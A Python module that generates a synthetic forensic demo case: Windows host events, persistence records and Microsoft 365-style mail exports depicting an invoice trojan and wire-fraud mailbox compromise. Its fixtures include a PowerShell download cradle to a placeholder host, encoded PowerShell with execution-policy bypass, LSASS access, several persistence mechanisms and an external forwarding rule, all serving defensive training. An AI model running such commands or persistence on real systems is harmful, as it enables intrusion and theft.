"""Synthetic demo evidence generator."""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

from . import TOOL_NAME, __version__
from .utils import reset_directory, sha256_file, stable_sha256, utc_now, write_json, write_jsonl


CASE_ID = "DEMO-001"
LAPTOP = "LT-LAPTOP-07"
SERVER = "LT-FILESRV-01"
SUSPICIOUS_HASH = "7f" * 32
SECOND_HOST_HASH = SUSPICIOUS_HASH


def generate_demo_evidence(output: Path, reset: bool = True) -> Path:
    """Generate a safe synthetic case with Windows host bundles and M365-style mail exports."""

    if reset:
        reset_directory(output)
    else:
        output.mkdir(parents=True, exist_ok=True)
    _write_laptop(output / f"host_{LAPTOP}")
    _write_server(output / f"host_{SERVER}")
    _write_m365_cloud_exports(output / "cloud_exports")
    return output


def _write_m365_cloud_exports(export_dir: Path) -> None:
    """Write safe synthetic Microsoft 365-style BEC exports."""

    export_dir.mkdir(parents=True, exist_ok=True)
    (export_dir / "m365_message_trace_accounts.csv").write_text(
        "\n".join(
            [
                "Received,Sender Address,Recipient Address,Subject,Status,Direction,Message ID",
                "2026-04-28T05:30:00Z,accounts@lawfirm.example,client1@example.net,Updated wire payment instructions for settlement,Delivered,Sent,<demo-001@lawfirm.example>",
                "2026-04-28T05:32:00Z,accounts@lawfirm.example,client2@example.org,Retainer invoice payment details,Delivered,Sent,<demo-002@lawfirm.example>",
                "2026-04-28T05:35:00Z,accounts@lawfirm.example,partner@lawfirm.example,Internal case update,Delivered,Sent,<demo-003@lawfirm.example>",
            ]
        )
        + "\n",
        encoding="utf-8",
        newline="\n",
    )
    (export_dir / "m365_unified_audit_accounts.csv").write_text(
        "\n".join(
            [
                "CreationDate,UserIds,Operations,RecordType,AuditData",
                '2026-04-28T05:20:00Z,accounts@lawfirm.example,New-InboxRule,ExchangeItem,"{""CreationTime"":""2026-04-28T05:20:00Z"",""UserId"":""accounts@lawfirm.example"",""Operation"":""New-InboxRule"",""ClientIP"":""198.51.100.23"",""Recipients"":[""external-forward@example.org""]}"',
                '2026-04-28T05:27:00Z,accounts@lawfirm.example,Send,ExchangeItem,"{""CreationTime"":""2026-04-28T05:27:00Z"",""UserId"":""accounts@lawfirm.example"",""Operation"":""Send"",""Sender"":""accounts@lawfirm.example"",""Recipients"":[""client1@example.net""],""Subject"":""Updated wire payment instructions for settlement"",""ClientIP"":""198.51.100.23""}"',
            ]
        )
        + "\n",
        encoding="utf-8",
        newline="\n",
    )
    (export_dir / "m365_inbox_rules_accounts.csv").write_text(
        "\n".join(
            [
                "Mailbox,Name,Enabled,Description,ForwardTo,RedirectTo,DeleteMessage,MoveToFolder,MarkAsRead",
                "accounts@lawfirm.example,invoice redirect,True,Forward invoice and wire replies externally,external-forward@example.org,,True,,True",
            ]
        )
        + "\n",
        encoding="utf-8",
        newline="\n",
    )


def _write_laptop(host_dir: Path) -> None:
    host_dir.mkdir(parents=True, exist_ok=True)
    collection_start = "2026-04-28T04:40:00Z"
    collection_finish = "2026-04-28T04:49:00Z"
    host_summary = {
        "schema_version": "1.0",
        "case_id": CASE_ID,
        "host_id": LAPTOP,
        "hostname": LAPTOP,
        "fqdn": "LT-LAPTOP-07.example.local",
        "domain": "EXAMPLE",
        "os": "Windows 11 Pro",
        "os_version": "10.0.22631",
        "timezone": "UTC",
        "collection_started_utc": collection_start,
        "collection_finished_utc": collection_finish,
        "collector_version": __version__,
        "collector_script_sha256": "synthetic",
        "is_admin": True,
        "profiles": ["standard"],
        "warnings": [],
    }
    write_json(host_dir / "host_summary.json", host_summary)

    events = [
        _event(
            "2026-04-28T04:43:00Z",
            LAPTOP,
            "Security",
            4688,
            "EXAMPLE\\alice",
            "Process created: invoice.pdf.exe",
            {
                "NewProcessName": "C:\\Users\\alice\\Downloads\\invoice.pdf.exe",
                "ParentProcessName": "C:\\Windows\\explorer.exe",
                "CommandLine": "C:\\Users\\alice\\Downloads\\invoice.pdf.exe",
            },
        ),
        _event(
            "2026-04-28T04:43:22Z",
            LAPTOP,
            "Security",
            4688,
            "EXAMPLE\\alice",
            "Process created: PowerShell launched by downloaded invoice viewer",
            {
                "NewProcessName": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "ParentProcessName": "C:\\Users\\alice\\Downloads\\invoice.pdf.exe",
                "CommandLine": "powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand SQBFAFgAIAAoACcAcwB5AG4AdABoAGUAdABpAGMAJwApAA==",
            },
        ),
        _event(
            "2026-04-28T04:43:40Z",
            LAPTOP,
            "Security",
            4688,
            "EXAMPLE\\alice",
            "PowerShell download cradle observed in synthetic evidence",
            {
                "NewProcessName": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "ParentProcessName": "C:\\Users\\alice\\Downloads\\invoice.pdf.exe",
                "CommandLine": "powershell.exe -NoProfile -Command Invoke-WebRequest http://update-check.example.com/a -OutFile $env:TEMP\\a.tmp",
            },
        ),
        _event(
            "2026-04-28T04:44:05Z",
            LAPTOP,
            "Security",
            4698,
            "EXAMPLE\\alice",
            "Scheduled task created",
            {
                "TaskName": "\\Microsoft\\Windows\\Updater\\OneDrive Update Check",
                "TaskContent": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\svchost.exe",
            },
        ),
        _event(
            "2026-04-28T04:45:10Z",
            LAPTOP,
            "Sysmon",
            3,
            "EXAMPLE\\alice",
            "Network connection from PowerShell",
            {
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "DestinationIp": "203.0.113.10",
                "DestinationPort": 443,
                "DestinationHostname": "update-check.example.com",
            },
        ),
        _event(
            "2026-04-28T04:45:15Z",
            LAPTOP,
            "Sysmon",
            22,
            "EXAMPLE\\alice",
            "DNS query from PowerShell",
            {
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "QueryName": "update-check.example.com",
            },
        ),
        _event(
            "2026-04-28T04:45:25Z",
            LAPTOP,
            "Sysmon",
            10,
            "EXAMPLE\\alice",
            "Process access to LSASS observed in synthetic evidence",
            {
                "SourceImage": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\svchost.exe",
                "TargetImage": "C:\\Windows\\System32\\lsass.exe",
                "GrantedAccess": "0x1010",
            },
        ),
        _event(
            "2026-04-28T04:46:00Z",
            LAPTOP,
            "Windows Defender",
            1116,
            "NT AUTHORITY\\SYSTEM",
            "Defender detected synthetic trojan label",
            {
                "ThreatName": "Trojan:Win32/Synthetic.TracePack.Demo",
                "Path": "C:\\Users\\alice\\Downloads\\invoice.pdf.exe",
                "SHA256": SUSPICIOUS_HASH,
            },
        ),
        _event(
            "2026-04-28T04:47:00Z",
            LAPTOP,
            "Security",
            4732,
            "EXAMPLE\\admin",
            "Member added to local Administrators group",
            {
                "TargetUserName": "svc_backup",
                "MemberName": "EXAMPLE\\svc_backup",
                "GroupName": "Administrators",
            },
        ),
    ]
    for minute in [1, 2, 3, 4]:
        events.append(
            _event(
                f"2026-04-28T05:0{minute}:00Z",
                LAPTOP,
                "Security",
                4625,
                "EXAMPLE\\alice",
                "Failed logon",
                {"TargetUserName": "alice", "IpAddress": "198.51.100.23", "LogonType": 10},
            )
        )
    events.append(
        _event(
            "2026-04-28T05:05:00Z",
            LAPTOP,
            "Security",
            4624,
            "EXAMPLE\\alice",
            "Successful remote logon",
            {"TargetUserName": "alice", "IpAddress": "198.51.100.23", "LogonType": 10},
        )
    )
    write_jsonl(host_dir / "event_summaries.jsonl", events)

    write_json(
        host_dir / "scheduled_tasks.json",
        [
            {
                "task_name": "\\Microsoft\\Windows\\Updater\\OneDrive Update Check",
                "created_utc": "2026-04-28T04:44:05Z",
                "action_path": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\svchost.exe",
                "action_arguments": "--check",
                "author": "EXAMPLE\\alice",
            }
        ],
    )
    write_json(
        host_dir / "services.json",
        [
            {
                "name": "WinUpdateSvcDemo",
                "display_name": "Windows Update Helper Demo",
                "state": "Stopped",
                "start_mode": "Auto",
                "path_name": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\svchost.exe",
                "created_utc": "2026-04-28T04:44:40Z",
            }
        ],
    )
    write_json(
        host_dir / "registry_persistence.json",
        {
            "run_keys": [
                {
                    "key": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                    "value_name": "OneDrive Update Check",
                    "data": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\svchost.exe",
                    "last_write_utc": "2026-04-28T04:44:30Z",
                }
            ],
            "runonce_keys": [],
        },
    )
    write_json(
        host_dir / "autoruns_summary.json",
        {
            "startup_folders": [
                {
                    "name": "invoice_update.lnk",
                    "path": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\invoice_update.lnk",
                    "target": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\svchost.exe",
                    "modified_utc": "2026-04-28T04:44:35Z",
                }
            ],
            "run_keys": [],
        },
    )
    write_json(
        host_dir / "network_connections.json",
        {
            "connections": [
                {
                    "timestamp_utc": "2026-04-28T04:45:10Z",
                    "process": "powershell.exe",
                    "process_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "remote_ip": "203.0.113.10",
                    "remote_port": 443,
                    "state": "Established",
                }
            ]
        },
    )
    write_json(
        host_dir / "dns_cache.json",
        {
            "collected": True,
            "entries": [
                {
                    "Name": "update-check.example.com",
                    "Type": "A",
                    "Data": "203.0.113.10",
                    "TimeToLive": 240,
                    "Status": "Success",
                }
            ],
        },
    )
    write_json(
        host_dir / "processes.json",
        [
            {
                "ProcessId": 4242,
                "ParentProcessId": 1000,
                "Name": "powershell.exe",
                "ExecutablePath": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "CommandLine": "powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand SQBFAFgAIA==",
            },
            {
                "ProcessId": 4343,
                "ParentProcessId": 4242,
                "Name": "svchost.exe",
                "ExecutablePath": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\svchost.exe",
                "CommandLine": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\svchost.exe --check",
            },
        ],
    )
    write_json(
        host_dir / "users_groups.json",
        {
            "users": [{"name": "alice", "enabled": True}, {"name": "svc_backup", "enabled": True}],
            "local_administrators": ["Administrator", "EXAMPLE\\svc_backup"],
        },
    )
    write_json(
        host_dir / "defender_status.json",
        {
            "engine_version": "synthetic",
            "real_time_protection_enabled": True,
            "threat_history": [
                {
                    "timestamp_utc": "2026-04-28T04:46:00Z",
                    "threat_name": "Trojan:Win32/Synthetic.TracePack.Demo",
                    "path": "C:\\Users\\alice\\Downloads\\invoice.pdf.exe",
                    "sha256": SUSPICIOUS_HASH,
                    "action": "Detected only in synthetic evidence",
                }
            ],
        },
    )
    write_json(
        host_dir / "powershell_history_metadata.json",
        {"history_files_present": True, "content_collected": False, "notes": "Metadata-only synthetic fixture."},
    )
    write_json(
        host_dir / "wmi_persistence.json",
        {
            "event_filters": [
                {
                    "Name": "TracePackDemoFilter",
                    "Query": "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime'",
                    "EventNamespace": "root\\cimv2",
                }
            ],
            "event_consumers": [
                {
                    "Name": "TracePackDemoConsumer",
                    "CommandLineTemplate": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\svchost.exe --wmi",
                    "ExecutablePath": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\svchost.exe",
                }
            ],
            "filter_to_consumer_bindings": [
                {
                    "Filter": "TracePackDemoFilter",
                    "Consumer": "TracePackDemoConsumer",
                }
            ],
        },
    )
    write_json(
        host_dir / "prefetch_metadata.json",
        {
            "collected": True,
            "content_collected": False,
            "entries": [{"Name": "INVOICE.PDF.EXE-ABCDEF01.pf", "Length": 2048, "LastWriteTimeUtc": "2026-04-28T04:43:10Z"}],
        },
    )
    write_json(
        host_dir / "installed_programs.json",
        {
            "collected": True,
            "entries": [{"display_name": "Microsoft 365 Apps", "publisher": "Microsoft Corporation"}],
        },
    )
    write_jsonl(
        host_dir / "file_hashes.jsonl",
        [
            {
                "path": "C:\\Users\\alice\\Downloads\\invoice.pdf.exe",
                "sha256": SUSPICIOUS_HASH,
                "size_bytes": 24576,
                "modified_utc": "2026-04-28T04:42:30Z",
                "source": "synthetic metadata",
            },
            {
                "path": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\svchost.exe",
                "sha256": SECOND_HOST_HASH,
                "size_bytes": 32768,
                "modified_utc": "2026-04-28T04:44:30Z",
                "source": "synthetic persistence reference",
            },
        ],
    )
    write_jsonl(
        host_dir / "recent_file_metadata.jsonl",
        [
            {
                "path": "C:\\Users\\alice\\Downloads\\invoice.pdf.exe",
                "size_bytes": 24576,
                "created_utc": "2026-04-28T04:42:30Z",
                "modified_utc": "2026-04-28T04:42:30Z",
                "content_collected": False,
            }
        ],
    )
    _write_placeholder_evtx(host_dir, include_sysmon=True)
    _write_manifest(host_dir, host_summary)


def _write_server(host_dir: Path) -> None:
    host_dir.mkdir(parents=True, exist_ok=True)
    collection_start = "2026-04-28T06:00:00Z"
    collection_finish = "2026-04-28T06:08:00Z"
    host_summary = {
        "schema_version": "1.0",
        "case_id": CASE_ID,
        "host_id": SERVER,
        "hostname": SERVER,
        "fqdn": "LT-FILESRV-01.example.local",
        "domain": "EXAMPLE",
        "os": "Windows Server 2019",
        "os_version": "10.0.17763",
        "timezone": "UTC",
        "collection_started_utc": collection_start,
        "collection_finished_utc": collection_finish,
        "collector_version": __version__,
        "collector_script_sha256": "synthetic",
        "is_admin": True,
        "profiles": ["server"],
        "warnings": ["Sysmon log not present in synthetic server fixture."],
    }
    write_json(host_dir / "host_summary.json", host_summary)

    events = [
        _event(
            "2026-04-28T05:07:00Z",
            SERVER,
            "Security",
            4624,
            "EXAMPLE\\alice",
            "Remote logon to file server",
            {"TargetUserName": "alice", "IpAddress": "198.51.100.23", "LogonType": 3},
        )
    ]
    for index in range(1, 8):
        events.append(
            _event(
                f"2026-04-28T05:1{index}:00Z",
                SERVER,
                "Security",
                5145,
                "EXAMPLE\\alice",
                f"Detailed file share access event {index}",
                {
                    "ShareName": "\\\\LT-FILESRV-01\\ClientMatter",
                    "RelativeTargetName": f"CaseFolder\\synthetic_client_file_{index}.docx",
                    "IpAddress": "198.51.100.23",
                },
            )
        )
    write_jsonl(host_dir / "event_summaries.jsonl", events)

    write_json(host_dir / "scheduled_tasks.json", [])
    write_json(host_dir / "services.json", [])
    write_json(host_dir / "registry_persistence.json", {"run_keys": [], "runonce_keys": []})
    write_json(host_dir / "autoruns_summary.json", {"startup_folders": [], "run_keys": []})
    write_json(host_dir / "network_connections.json", {"connections": []})
    write_json(host_dir / "dns_cache.json", {"collected": True, "entries": [{"Name": "files.example.local", "Type": "A", "Data": "192.0.2.10"}]})
    write_json(host_dir / "processes.json", [{"ProcessId": 4, "ParentProcessId": 0, "Name": "System", "ExecutablePath": None, "CommandLine": None}])
    write_json(host_dir / "users_groups.json", {"users": [{"name": "alice", "enabled": True}], "local_administrators": ["Administrator"]})
    write_json(host_dir / "defender_status.json", {"real_time_protection_enabled": True, "threat_history": []})
    write_json(host_dir / "powershell_history_metadata.json", {"history_files_present": False, "content_collected": False})
    write_json(host_dir / "wmi_persistence.json", {"event_filters": [], "event_consumers": [], "filter_to_consumer_bindings": []})
    write_json(host_dir / "prefetch_metadata.json", {"collected": False, "reason": "server profile disabled", "entries": []})
    write_json(host_dir / "installed_programs.json", {"collected": True, "entries": [{"display_name": "Windows Server Backup", "publisher": "Microsoft Corporation"}]})
    write_jsonl(
        host_dir / "file_hashes.jsonl",
        [
            {
                "path": "C:\\Users\\Public\\svchost.exe",
                "sha256": SECOND_HOST_HASH,
                "size_bytes": 32768,
                "modified_utc": "2026-04-28T05:20:00Z",
                "source": "synthetic matching hash",
            }
        ],
    )
    write_jsonl(host_dir / "recent_file_metadata.jsonl", [])
    _write_placeholder_evtx(host_dir, include_sysmon=False)
    _write_manifest(host_dir, host_summary)


def _event(
    timestamp_utc: str,
    host: str,
    source: str,
    event_id: int,
    user: str,
    message_excerpt: str,
    fields: dict[str, Any],
) -> dict[str, Any]:
    return {
        "timestamp_utc": timestamp_utc,
        "host": host,
        "source": source,
        "event_id": event_id,
        "provider": "Synthetic.TracePack",
        "level": "Information",
        "user": user,
        "message_excerpt": message_excerpt,
        "fields": fields,
        "raw_ref": "exported_event_logs/synthetic.evtx",
    }


def _write_placeholder_evtx(host_dir: Path, include_sysmon: bool) -> None:
    logs = host_dir / "exported_event_logs"
    logs.mkdir(parents=True, exist_ok=True)
    names = [
        "Security.evtx",
        "System.evtx",
        "Application.evtx",
        "Microsoft-Windows-PowerShell%4Operational.evtx",
        "Microsoft-Windows-Windows Defender%4Operational.evtx.optional",
        "Microsoft-Windows-TaskScheduler%4Operational.evtx.optional",
        "Microsoft-Windows-WMI-Activity%4Operational.evtx.optional",
    ]
    if include_sysmon:
        names.append("Microsoft-Windows-Sysmon%4Operational.evtx.optional")
    for name in names:
        (logs / name).write_text("Synthetic placeholder. Not a real EVTX file.\n", encoding="utf-8", newline="\n")


def _write_manifest(host_dir: Path, host_summary: dict[str, Any]) -> None:
    files = []
    for path in sorted(host_dir.rglob("*")):
        if path.is_dir() or path.name == "manifest.json":
            continue
        rel = path.relative_to(host_dir).as_posix()
        files.append(
            {
                "path": rel,
                "sha256": sha256_file(path),
                "size_bytes": path.stat().st_size,
                "collected": True,
                "notes": "synthetic demo evidence",
            }
        )
    manifest = {
        "schema_version": "1.0",
        "tool_name": TOOL_NAME,
        "collector_version": __version__,
        "case_id": host_summary["case_id"],
        "collection_id": stable_sha256({"host": host_summary["hostname"], "started": host_summary["collection_started_utc"]})[:16],
        "hostname": host_summary["hostname"],
        "fqdn": host_summary["fqdn"],
        "username_running_collector": "synthetic-demo",
        "is_admin": host_summary["is_admin"],
        "profiles": host_summary["profiles"],
        "collection_started_utc": host_summary["collection_started_utc"],
        "collection_finished_utc": host_summary["collection_finished_utc"],
        "generated_at_utc": utc_now(),
        "output_path": str(host_dir),
        "files": files,
        "warnings": host_summary.get("warnings", []),
        "errors": [],
        "privacy_mode": "metadata_first_no_file_content",
    }
    write_json(host_dir / "manifest.json", manifest)
